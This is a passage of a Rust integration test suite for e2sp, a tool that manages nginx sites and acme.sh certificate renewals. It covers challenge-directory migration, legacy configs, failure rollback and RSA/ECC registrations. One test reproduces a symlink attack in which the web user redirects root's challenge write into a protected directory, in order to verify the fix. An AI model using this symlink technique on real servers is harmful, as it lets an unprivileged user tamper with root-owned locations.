            assert_renewable_registration(&site, CHALLENGE_ROOT);
            assert_eq!(installed_serial(&site), certificate);
            assert_no_challenges_in(&site);
        }
    }

    /// Gives `site` the port 80 block of e2sp 0.1.x, which nginx then runs. Returns
    /// it.
    fn load_legacy_http(site: &SslTestSite) -> String {
        let old = legacy_config(LEGACY_HTTP, site, "8.5");
        reload_completely(|| {
            std::fs::write(site.conf(), &old).unwrap();
            reload_nginx_checked();
        });
        old
    }

    /// The port 80 block in the config of `site`.
    fn http_block(site: &SslTestSite) -> String {
        let config = std::fs::read_to_string(site.conf()).unwrap();
        let end = config.find(HTTPS_CONFIG_MARKER).unwrap_or(config.len());
        config[..end].trim_end().to_string()
    }

    /// `update --ssl` reuses the certificate of a site with an old config, whichever
    /// directory its registration names, and whether it was removed or not. The
    /// config serves the directory outside the sites from then on, and renewals use
    /// it.
    #[test]
    #[ignore]
    fn test_challenge_update_of_old_config_moves_it_as_root() {
        let _root = root_test_lock();
        if !fake_or_pebble_acme_or_skip("test_challenge_update_of_old_config_moves_it_as_root") {
            return;
        }
        let mut cleanup = x67_guard("challenge-update.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        e2sp_ok(&["spawn", site.0, "--ssl", "--no-wp"]);
        cleanup.delete_site = true;
        let new = http_block(&site);
        let mut certificate = installed_serial(&site);
        for (webroot, active) in [
            (CHALLENGE_ROOT, false),
            (CHALLENGE_ROOT, true),
            (&*site.root(), false),
            (&*site.root(), true),
        ] {
            leave_registration(&site, &mut cleanup, webroot, active);
            spawn_static_http_site(&site, &mut cleanup);
            load_legacy_http(&site);

            let out = e2sp_ok(&["update", site.0, "--ssl"]);

            assert!(out.contains("skipping issuance"), "{out}");
            assert_eq!(installed_serial(&site), certificate);
            assert_eq!(http_block(&site), new);
            assert_renewable_registration(&site, CHALLENGE_ROOT);
            assert_no_challenges_in(&site);
            if in_pebble_image() {
                assert_renews(&site, CHALLENGE_ROOT);
                certificate = installed_serial(&site);
            }
        }
    }

    /// With the real acme.sh, whenever a failed `update --ssl` of an old site leaves
    /// a registration, a renewal works: after a CA that refused the domain, if there
    /// was one before, and after the last `nginx -t` failed. Without one, the old
    /// config is back.
    #[test]
    #[ignore]
    fn test_pebble_failed_update_of_old_config_can_renew_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_failed_update_of_old_config_can_renew_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-old.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let update = ["update", site.0, "--ssl"];
        spawn_static_http_site(&site, &mut cleanup);
        let new = http_block(&site);
        let old = load_legacy_http(&site);
        let renews = || {
            assert_eq!(http_block(&site), new);
            let conf = std::fs::read_to_string(site.acme_conf()).unwrap();
            assert!(conf.contains(&webroot_line(CHALLENGE_ROOT)), "{conf}");
            let (code, out) = real_acme(&["--renew", "-d", site.0, "--force"]);
            assert!(out.contains("Cert success"), "{code:?}: {out}");
            assert_no_challenges_in(&site);
        };

        let dns = BrokenDns::new(site.0);
        let (code, out) = pebble_e2sp(&mut cleanup, &update, &[]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Domain verification failed"), "{out}");
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), old);
        assert!(!std::path::Path::new(&site.acme_conf()).exists());

        let root = site.root();
        let issue = ["--issue", "-d", site.0, "--webroot", &root, "--force"];
        let (code, out) = real_acme(&[&issue[..], &["--server", "letsencrypt"]].concat());
        assert_eq!(code, Some(1), "{out}");
        let (code, out) = pebble_e2sp(&mut cleanup, &update, &[]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("stay in the Nginx config"), "{out}");
        drop(dns);
        renews();

        e2sp_ok(&["delete", site.0]);
        spawn_static_http_site(&site, &mut cleanup);
        load_legacy_http(&site);
        let calls = tempfile::NamedTempFile::new().unwrap();
        let calls = calls.path().display();
        // The fourth check is the one after all steps.
        let script = format!(
            "if [ \"$1\" = -t ]; then echo >>'{calls}'; \
             [ \"$(wc -l <'{calls}')\" -ne 4 ] || exit 1; fi\n\
             exec /usr/sbin/nginx \"$@\""
        );
        let (_shims, path) = urls_path_shim("nginx", &script);
        let (code, out) = pebble_e2sp(&mut cleanup, &update, &[("PATH", &path)]);
        assert_eq!(code, Some(1), "{out}");
        assert!(
            out.contains("except the lines for ACME challenges"),
            "{out}"
        );
        renews();
    }

    /// The real acme.sh cannot renew a registration without `Le_Webroot`, and does not
    /// look for another way; e2sp tells.
    #[test]
    #[ignore]
    fn test_pebble_registration_without_webroot_is_told_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_registration_without_webroot_is_told_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-bare.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        pebble_ok(&mut cleanup, &spawn);
        leave_registration(&site, &mut cleanup, "", true);
        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[]);
        assert_eq!(code, Some(0), "{out}");
        assert!(out.contains("fail: acme.sh knows no way"), "{out}");
        let (code, out) = real_acme(&["--renew", "-d", site.0, "--force"]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("at least one validation method"), "{out}");
    }

    /// With the real acme.sh: a registration from before the move is reused
    /// without a request to the CA, and then renews without the site directory.
    #[test]
    #[ignore]
    fn test_pebble_respawn_moves_old_registration_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_respawn_moves_old_registration_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-move.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        pebble_ok(&mut cleanup, &spawn);
        for active in [false, true] {
            leave_registration(&site, &mut cleanup, &site.root(), active);
            let requests = std::fs::read(PEBBLE_REQUESTS).unwrap();
            let out = pebble_ok(&mut cleanup, &spawn);
            assert!(out.contains("not through the site directory"), "{out}");
            assert_eq!(std::fs::read(PEBBLE_REQUESTS).unwrap(), requests);
            assert_renewable_registration(&site, CHALLENGE_ROOT);
            assert_renews(&site, CHALLENGE_ROOT);
            assert_no_challenges_in(&site);
        }
    }

    /// Ctrl-C during the challenge of a `spawn`: the token stays, but outside the
    /// site. Config and registration fit together, so a renewal works.
    #[test]
    #[ignore]
    fn test_pebble_interrupted_spawn_leaves_nothing_in_the_site_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_interrupted_spawn_leaves_nothing_in_the_site_as_root")
        {
            return;
        }
        let _dir = WithoutChallengeDir::new();
        let mut cleanup = x67_guard("pebble-killed.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        cleanup.delete_site = true;
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        let tokens = interrupt_stalled_issue(&spawn, CHALLENGE_ROOT);
        assert_no_challenges_in(&site);
        let conf = std::fs::read_to_string(site.acme_conf()).unwrap();
        assert!(conf.contains(&webroot_line(CHALLENGE_ROOT)), "{conf}");

        let (code, out) = real_acme(&["--renew", "-d", site.0, "--force"]);
        assert_eq!(code, Some(0), "{out}");
        assert_no_challenges_in(&site);
        // acme.sh removes only its own.
        assert_eq!(challenge_tokens(CHALLENGE_ROOT), tokens);
    }

    /// The real acme.sh saves the new webroot before the CA refuses the domain. A
    /// registration from before the spawn has its own again afterwards.
    #[test]
    #[ignore]
    fn test_pebble_refused_spawn_keeps_the_earlier_webroot_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_refused_spawn_keeps_the_earlier_webroot_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-earlier.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let _dns = BrokenDns::new(site.0);
        let elsewhere = tempfile::TempDir::new().unwrap();
        let webroot = elsewhere.path().to_str().unwrap();
        let issue = ["--issue", "-d", site.0, "--webroot", webroot];
        let (code, out) = real_acme(&[&issue[..], &["--server", "letsencrypt"]].concat());
        assert_eq!(code, Some(1), "{out}");
        let conf = || std::fs::read_to_string(site.acme_conf()).unwrap();
        assert!(conf().contains(&webroot_line(webroot)), "{}", conf());

        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("has its webroot back"), "{out}");
        assert!(conf().contains(&webroot_line(webroot)), "{}", conf());
        assert!(!conf().contains(CHALLENGE_ROOT), "{}", conf());
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
    }

    /// Gives `site`, which has HTTPS, the config and the webroot of e2sp 0.1.x again.
    fn make_legacy_https(site: &SslTestSite) {
        let [http, https] =
            [LEGACY_HTTP, LEGACY_HTTPS].map(|template| legacy_config(template, site, "8.5"));
        set_webroot(&site.acme_conf(), &site.root());
        reload_completely(|| {
            std::fs::write(site.conf(), format!("{http}\n{https}")).unwrap();
            reload_nginx_checked();
        });
    }

    /// Has the real acme.sh renew `site` with a CA that never answers the challenge
    /// request, and kills it then: what it has put into its webroot stays there.
    fn kill_stalled_renewal(site: &SslTestSite) {
        let ca = StalledCa::start();
        let mut acme = std::process::Command::new(INSTALLED_ACME)
            .args(["--renew", "-d", site.0, "--force"])
            .env("CURL_HOME", ca.curl_home.path())
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let stalled_curl = || pid_of_command(&["curl", "/chalZ/"]);
        let stalled = poll_for(60, || stalled_curl().is_some());
        acme.kill().unwrap();
        acme.wait().unwrap();
        assert!(stalled, "acme.sh never sent the challenge request");
        let curl = stalled_curl().unwrap();
        // SAFETY: plain `kill` of the child that acme.sh has left.
        unsafe { libc::kill(curl.parse().unwrap(), libc::SIGKILL) };
        assert!(poll_for(5, || pid_dead(&curl)), "curl {curl} survived");
    }

    /// The attack that needs no race: the site's challenge directory is a symlink to one
    /// that only root can open. Before the move acme.sh, as root, writes into it; after
    /// it, nothing gets there, and renewals work.
    #[test]
    #[ignore]
    fn test_pebble_migration_ends_the_redirected_write_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_migration_ends_the_redirected_write_as_root") {
            return;
        }
        let _dir = WithoutChallengeDir::new();
        let mut cleanup = x67_guard("pebble-attack.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        let new = std::fs::read_to_string(site.conf()).unwrap();
        make_legacy_https(&site);
        let victim = tempfile::TempDir::new().unwrap(); // root's, 0700
        let in_victim = || std::fs::read_dir(victim.path()).unwrap().count();
        let link = format!("{}/.well-known/acme-challenge", site.root());
        plant_link_as_web_user(&link, victim.path().to_str().unwrap());

        kill_stalled_renewal(&site);
        assert_eq!(in_victim(), 1, "the attack does not work any more");
        let token = std::fs::read_dir(victim.path()).unwrap().next().unwrap();
        std::fs::remove_file(token.unwrap().path()).unwrap();
        let changed = || {
            std::fs::metadata(victim.path())
                .unwrap()
                .modified()
                .unwrap()
        };
        let untouched = changed();

        let certificate = installed_serial(&site);
        let requests = std::fs::read(PEBBLE_REQUESTS).unwrap();
        pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
        assert_eq!(std::fs::read(PEBBLE_REQUESTS).unwrap(), requests);
        assert_eq!(installed_serial(&site), certificate);
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), new);
        assert_renewable_registration(&site, CHALLENGE_ROOT);

        kill_stalled_renewal(&site);
        assert_eq!(challenge_tokens(CHALLENGE_ROOT).len(), 1);
        assert_renews(&site, CHALLENGE_ROOT);
        redirect_http_to_https(&site);
        assert_renews(&site, CHALLENGE_ROOT);
        assert_eq!((in_victim(), changed()), (0, untouched));
    }

    /// Port 80 redirects to an HTTPS block written by hand, which only looks into the
    /// site: with the new webroot every renewal would fail. So the site stays as it is and
    /// renews, until somebody has added the lines.
    #[test]
    #[ignore]
    fn test_pebble_migration_refuses_an_https_block_without_the_lines_as_root() {
        let _root = root_test_lock();
        let test = "test_pebble_migration_refuses_an_https_block_without_the_lines_as_root";
        if !pebble_acme_or_skip(test) {
            return;
        }
        let mut cleanup = x67_guard("pebble-by-hand.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        set_webroot(&site.acme_conf(), &site.root());
        let http = legacy_config(LEGACY_HTTP, &site, "8.5");
        let by_hand = |lines: &str| {
            let (root, ssl) = (site.root(), site.ssl_root());
            format!(
                "{http}\nserver {{\n  listen 443 ssl;\n  server_name {};\n  root {root};\n  \
                 ssl_certificate {ssl}/fullchain.pem;\n  ssl_certificate_key {ssl}/privkey.pem;\n\
                 {lines}}}\n",
                site.0
            )
        };
        std::fs::write(site.conf(), by_hand("")).unwrap();
        redirect_http_to_https(&site);
        let redirecting = std::fs::read_to_string(site.conf()).unwrap();
        assert_renews(&site, &site.root());

        let (code, out) = pebble_e2sp(&mut cleanup, &["migrate-acme", site.0], &[]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("written or edited by hand"), "{out}");
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), redirecting);
        assert_renews(&site, &site.root());

        let start = out.find("    # Serve ACME challenges").unwrap();
        let lines = &out[start..out.find("  Add them, run").unwrap()];
        std::fs::write(site.conf(), by_hand(lines)).unwrap();
        redirect_http_to_https(&site);
        pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
        assert_renews(&site, CHALLENGE_ROOT);
    }

    /// Runs `e2sp <command>` on `site` and waits for its reload.
    fn toggle(site: &SslTestSite, command: &str) {
        reload_completely(|| {
            e2sp_ok(&[command, site.0]);
        });
    }

    /// The real acme.sh renews a site that was moved while it was deactivated, once it is
    /// active again; also if port 80 only redirects to its HTTPS block.
    #[test]
    #[ignore]
    fn test_pebble_migration_moves_a_deactivated_site_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_migration_moves_a_deactivated_site_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-off.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        for redirects in [false, true] {
            make_legacy_https(&site);
            if redirects {
                redirect_http_to_https(&site);
            }
            assert_renews(&site, &site.root());
            toggle(&site, "deactivate");
            let requests = std::fs::read(PEBBLE_REQUESTS).unwrap();
            let out = pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
            assert!(out.contains("(1 changed, "), "{out}");
            let out = pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
            assert!(out.contains("(0 changed, 1 unchanged, "), "{out}");
            assert_eq!(std::fs::read(PEBBLE_REQUESTS).unwrap(), requests);
            toggle(&site, "activate");
            assert_renewable_registration(&site, CHALLENGE_ROOT);
            assert_renews(&site, CHALLENGE_ROOT);
            assert_no_challenges_in(&site);
        }
    }

    /// Port 80 of a deactivated site redirects to an HTTPS block written by hand: nginx
    /// would not notice that renewals fail after a move. So the site stays as it is, and
    /// renews once it is active, until somebody has added the lines.
    #[test]
    #[ignore]
    fn test_pebble_migration_refuses_a_deactivated_site_without_a_proof_as_root() {
        let _root = root_test_lock();
        let test = "test_pebble_migration_refuses_a_deactivated_site_without_a_proof_as_root";
        if !pebble_acme_or_skip(test) {
            return;
        }
        let mut cleanup = x67_guard("pebble-off-by-hand.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        make_legacy_https(&site);
        let anchor = "    # Your original locations\n";
        let edited = std::fs::read_to_string(site.conf()).unwrap();
        std::fs::write(site.conf(), edited.replace(anchor, "")).unwrap();
        redirect_http_to_https(&site);
        assert_renews(&site, &site.root());
        toggle(&site, "deactivate");
        let off = format!("{}.deactivated", site.conf());
        let before = std::fs::read_to_string(&off).unwrap();

        let (code, out) = pebble_e2sp(&mut cleanup, &["migrate-acme", site.0], &[]);
        assert_eq!(code, Some(1), "{out}");
        assert_eq!(std::fs::read_to_string(&off).unwrap(), before);
        toggle(&site, "activate");
        assert_renews(&site, &site.root());
        toggle(&site, "deactivate");

        // The lines go into the HTTPS block; e2sp changes the other one itself.
        let start = out.find("    # Serve ACME challenges").unwrap();
        let lines = &out[start..out.find("  Activate it, then").unwrap()];
        let place = "    # Strong SSL settings\n";
        assert_eq!(before.matches(place).count(), 1);
        std::fs::write(&off, before.replace(place, &format!("{lines}{place}"))).unwrap();
        pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
        toggle(&site, "activate");
        assert_renews(&site, CHALLENGE_ROOT);
    }

    /// A deactivated site renews today only because its other locations lift what the
    /// `server` block says, or because the token is in the site directory. The new location
    /// inherits that rule, so the site stays as it is, and renews once it is active.
    #[test]
    #[ignore]
    fn test_pebble_migration_refuses_a_deactivated_site_with_a_rule_for_all_as_root() {
        let _root = root_test_lock();
        let test = "test_pebble_migration_refuses_a_deactivated_site_with_a_rule_for_all_as_root";
        if !pebble_acme_or_skip(test) {
            return;
        }
        let mut cleanup = x67_guard("pebble-off-rule.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        // In the port 80 block, or in that for HTTPS, to which port 80 then redirects.
        for (is_https, rule, lifted, named) in [
            (
                false,
                "if (!-f $request_filename) { return 404; }",
                "",
                "`if (!-f $request_filename)`",
            ),
            (true, "deny all;", "allow all;", "`deny all`"),
            (
                true,
                "auth_basic \"QA\"; auth_basic_user_file /none; satisfy any; deny all;",
                "auth_basic off; allow all;",
                "`auth_basic QA`",
            ),
        ] {
            make_legacy_https(&site);
            let old = std::fs::read_to_string(site.conf()).unwrap();
            let (listen, location) = if is_https {
                ("    listen 443 ssl http2;\n", "\n    location / {\n")
            } else {
                ("   listen 80;\n", "\n   location / {\n")
            };
            assert!(old.matches(listen).count() == 1 && old.matches(location).count() == 1);
            let edited = old
                .replace(listen, &format!("{listen}{rule}\n"))
                .replace(location, &format!("{location}{lifted}\n"));
            std::fs::write(site.conf(), edited).unwrap();
            if is_https {
                redirect_http_to_https(&site);
            } else {
                reload_completely(reload_nginx_checked);
            }
            assert_renews(&site, &site.root());
            toggle(&site, "deactivate");
            let off = format!("{}.deactivated", site.conf());
            let before = std::fs::read(&off).unwrap();
            let registration = std::fs::read(site.acme_conf()).unwrap();

            let (code, out) = pebble_e2sp(&mut cleanup, &["migrate-acme", site.0], &[]);
            assert_eq!(code, Some(1), "{out}");
            assert!(out.contains(named), "{out}");
            assert_eq!(std::fs::read(&off).unwrap(), before);
            assert_eq!(std::fs::read(site.acme_conf()).unwrap(), registration);
            toggle(&site, "activate");
            assert_renews(&site, &site.root());
        }
    }

    // ===== END ACME challenge directory =====

    // ===== BEGIN two acme.sh directories: RSA (`<d>`) and ECC (`<d>_ecc`) =====
    // Root-only `#[ignore]` tests on `two-keys-*.e2sp.test`. Without `--ecc` acme.sh
    // only sees the RSA directory if there is one, but issues into the other.

    /// acme.sh's directory for a certificate of `site` with an RSA key.
    fn rsa_dir(site: &SslTestSite) -> String {
        format!("{ACME_HOME}/{}", site.0)
    }

    /// The domain confs of `site`, RSA first.
    fn domain_confs(site: &SslTestSite) -> [String; 2] {
        [
            format!("{}/{}.conf", rsa_dir(site), site.0),
            site.acme_conf(),
        ]
    }

    /// Puts a self-signed certificate of `site` into acme.sh's directory `dir`, as if
    /// acme.sh had issued it, `valid` or long expired, and with this `conf` file.
    fn put_certificate(site: &SslTestSite, dir: &str, conf: &str, webroot: &str, valid: bool) {
        let years = if valid {
            ["2020", "2120"]
        } else {
            ["2020", "2021"]
        };
        let [from, to] = years.map(|year| format!("{year}0101000000Z"));
        std::fs::create_dir_all(dir).unwrap();
        let (key, chain) = (
            format!("{dir}/{}.key", site.0),
            format!("{dir}/fullchain.cer"),
        );
        let made = std::process::Command::new("openssl")
            .args(["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-subj"])
            .arg(format!("/CN={}", site.0))
            .args(["-not_before", &from, "-not_after", &to])
            .args(["-keyout", &key, "-out", &chain])
            .output()
            .unwrap();
        assert!(made.status.success(), "{made:?}");
        let text = format!(
            "Le_Domain='{}'\nLe_Alt='no'\n{}\nLe_Keylength='2048'\n",
            site.0,
            webroot_line(webroot)
        );
        std::fs::write(conf, text).unwrap();
    }

    /// `site` with no trace in acme.sh; both directories are removed at the end.
    fn two_keys_guard(domain: &'static str) -> (SslCleanup, RemoveOnDrop) {
        let cleanup = x67_guard(domain);
        let dir = rsa_dir(&cleanup.site);
        assert!(!std::path::Path::new(&dir).exists(), "{dir} already exists");
        (cleanup, RemoveOnDrop(dir))
    }

    /// Which of [`domain_confs`] exist: what acme.sh renews.
    fn registered(site: &SslTestSite) -> [bool; 2] {
        domain_confs(site).map(|conf| std::path::Path::new(&conf).is_file())
    }

    /// Next to the leftover of an RSA certificate, expired or without any file, a new
    /// one is found where acme.sh put it. Later runs reuse it, so the CA is asked once.
    #[test]
    #[ignore]
    fn test_two_keys_issue_beside_an_rsa_leftover_as_root() {
        let _root = root_test_lock();
        if !fake_or_pebble_acme_or_skip("test_two_keys_issue_beside_an_rsa_leftover_as_root") {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-left.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        for expired in [true, false] {
            if expired {
                let removed = format!("{}.removed", domain_confs(&site)[0]);
                put_certificate(&site, &rsa_dir(&site), &removed, &site.root(), false);
            } else {
                std::fs::remove_dir_all(rsa_dir(&site)).unwrap();
                std::fs::create_dir(rsa_dir(&site)).unwrap();
                std::fs::remove_dir_all(site.acme_dir()).unwrap();
            }
            pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
            assert_renewable_registration(&site, CHALLENGE_ROOT);
            assert_eq!(registered(&site), [false, true]);
            let certificate = installed_serial(&site);
            pebble_ok(&mut cleanup, &["delete", site.0]);
            assert_eq!(registered(&site), [false, false]);

            pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
            assert_eq!(installed_serial(&site), certificate);
            pebble_ok(&mut cleanup, &["delete", site.0]);

            pebble_ok(&mut cleanup, &["spawn", site.0, "--no-wp"]);
            pebble_ok(&mut cleanup, &["update", site.0, "--ssl"]);
            assert_eq!(installed_serial(&site), certificate);
            assert_eq!(registered(&site), [false, true]);
            pebble_ok(&mut cleanup, &["delete", site.0]);
            cleanup.delete_site = false;
        }
    }

    /// A `spawn` or `update` that fails after the certificate was issued next to an
    /// RSA leftover ends its renewals, and leaves the leftover as it is.
    #[test]
    #[ignore]
    fn test_two_keys_failure_unregisters_the_new_certificate_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_failure_unregisters_the_new_certificate_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-fail.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let removed = format!("{}.removed", domain_confs(&site)[0]);
        put_certificate(&site, &rsa_dir(&site), &removed, &site.root(), false);
        let leftover = std::fs::read(&removed).unwrap();
        // Only the reload command of acme.sh runs systemctl.
        let (_shims, path) = urls_path_shim("systemctl", "exit 1");
        for update in [false, true] {
            let args = if update {
                pebble_ok(&mut cleanup, &["spawn", site.0, "--no-wp"]);
                ["update", site.0, "--ssl"].to_vec()
            } else {
                ["spawn", site.0, "--ssl", "--no-wp"].to_vec()
            };
            let (code, out) = pebble_e2sp(&mut cleanup, &args, &[("PATH", &path)]);
            assert_eq!(code, Some(1), "{out}");
            assert!(out.contains("Failed to install SSL certificate"), "{out}");
            assert_eq!(registered(&site), [false, false], "{out}");
            assert_eq!(std::fs::read(&removed).unwrap(), leftover);
            if !update {
                assert_rolled_back(&site);
            }
            std::fs::remove_dir_all(site.acme_dir()).unwrap();
        }
    }

    /// The same failure of `update` on a site with an old config: the new challenge
    /// locations go if no registration is left, whatever hides the new one, and stay
    /// for an earlier one with the other kind of key.
    #[test]
    #[ignore]
    fn test_two_keys_failed_update_of_old_config_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_failed_update_of_old_config_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-old.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        spawn_static_http_site(&site, &mut cleanup);
        let new = http_block(&site);
        let [rsa, _] = domain_confs(&site);
        // Only the reload command of acme.sh runs systemctl.
        let (_shims, path) = urls_path_shim("systemctl", "exit 1");
        for earlier in [false, true] {
            let old = load_legacy_http(&site);
            let conf = if earlier {
                rsa.clone()
            } else {
                format!("{rsa}.removed")
            };
            put_certificate(&site, &rsa_dir(&site), &conf, &site.root(), false);
            let registration = std::fs::read(&conf).unwrap();

            let update = ["update", site.0, "--ssl"];
            let (code, out) = pebble_e2sp(&mut cleanup, &update, &[("PATH", &path)]);

            assert_eq!(code, Some(1), "{out}");
            assert!(out.contains("Failed to install SSL certificate"), "{out}");
            assert_eq!(registered(&site), [earlier, false], "{out}");
            assert_eq!(std::fs::read(&conf).unwrap(), registration);
            let config = std::fs::read_to_string(site.conf()).unwrap();
            assert_eq!(
                config.trim_end(),
                if earlier { &*new } else { old.trim_end() }
            );
            std::fs::remove_dir_all(rsa_dir(&site)).unwrap();
            std::fs::remove_dir_all(site.acme_dir()).unwrap();
        }
    }

    /// Two certificates that acme.sh renews: one is reused, but both stop writing
    /// into the site, and `delete` ends the renewals of both.
    #[test]
    #[ignore]
    fn test_two_keys_spawn_moves_both_registrations_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_spawn_moves_both_registrations_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-both.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let [rsa, ecc] = domain_confs(&site);
        put_certificate(&site, &rsa_dir(&site), &rsa, &site.root(), true);
        put_certificate(&site, &site.acme_dir(), &ecc, &site.root(), true);
        let kept = serial_of(&std::fs::read(format!("{}/fullchain.cer", rsa_dir(&site))).unwrap());

        let out = pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);

        assert!(out.contains("skipping issuance"), "{out}");
        assert_eq!(Some(installed_serial(&site)), kept);
        for conf in [&rsa, &ecc] {
            let text = std::fs::read_to_string(conf).unwrap();
            assert!(
                text.contains(&webroot_line(CHALLENGE_ROOT)),
                "{conf}: {text}"
            );
        }
        pebble_ok(&mut cleanup, &["delete", site.0]);
        cleanup.delete_site = false;
        assert_eq!(registered(&site), [false, false]);
    }

    /// `migrate-acme` moves both, as acme.sh renews both.
    #[test]
    #[ignore]
    fn test_two_keys_migration_moves_both_registrations_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_migration_moves_both_registrations_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-move.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        make_legacy_https(&site);
        let confs = domain_confs(&site);
        put_certificate(&site, &rsa_dir(&site), &confs[0], &site.root(), true);
        pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
        for conf in &confs {
            let text = std::fs::read_to_string(conf).unwrap();
            assert!(text.contains(&webroot_line(CHALLENGE_ROOT)), "{text}");
        }
        let out = pebble_ok(&mut cleanup, &["migrate-acme", site.0]);
        assert!(out.contains("nothing to change"), "{out}");
    }

    /// Two earlier registrations with expired certificates: a refused `spawn` keeps
    /// both, each with its own webroot, though acme.sh wrote the new one into the ECC
    /// one.
    #[test]
    #[ignore]
    fn test_two_keys_refused_spawn_keeps_both_webroots_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_refused_spawn_keeps_both_webroots_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-refused.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let [rsa, ecc] = domain_confs(&site);
        put_certificate(&site, &rsa_dir(&site), &rsa, "/srv/rsa", false);
        put_certificate(&site, &site.acme_dir(), &ecc, "/srv/ecc", false);
        let _dns = in_pebble_image().then(|| BrokenDns::new(site.0));

        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[(FAKE_ACME_FAIL_ENV, "issue")]);

        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Domain verification failed"), "{out}");
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        for (conf, webroot) in [(rsa, "/srv/rsa"), (ecc, "/srv/ecc")] {
            let text = std::fs::read_to_string(&conf).unwrap();
            assert!(text.contains(&webroot_line(webroot)), "{conf}: {text}");
        }
        let both = format!(
            "`acme.sh --remove -d {0}` and `acme.sh --remove -d {0} --ecc`",
            site.0
        );
        assert!(out.contains(&both), "{out}");
    }

    /// `delete` ends every renewal, with and without a config of the site, also one
    /// hidden behind an empty RSA directory.
    #[test]
    #[ignore]
    fn test_two_keys_delete_unregisters_both_as_root() {
        let _root = root_test_lock();
        let test = "test_two_keys_delete_unregisters_both_as_root";
        if !fake_or_pebble_acme_or_skip(test) {
            return;
        }
        let (mut cleanup, _rsa) = two_keys_guard("two-keys-delete.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let confs = domain_confs(&site);
        for with_config in [true, false] {
            for both in [true, false] {
                std::fs::create_dir_all(rsa_dir(&site)).unwrap();
                if both {
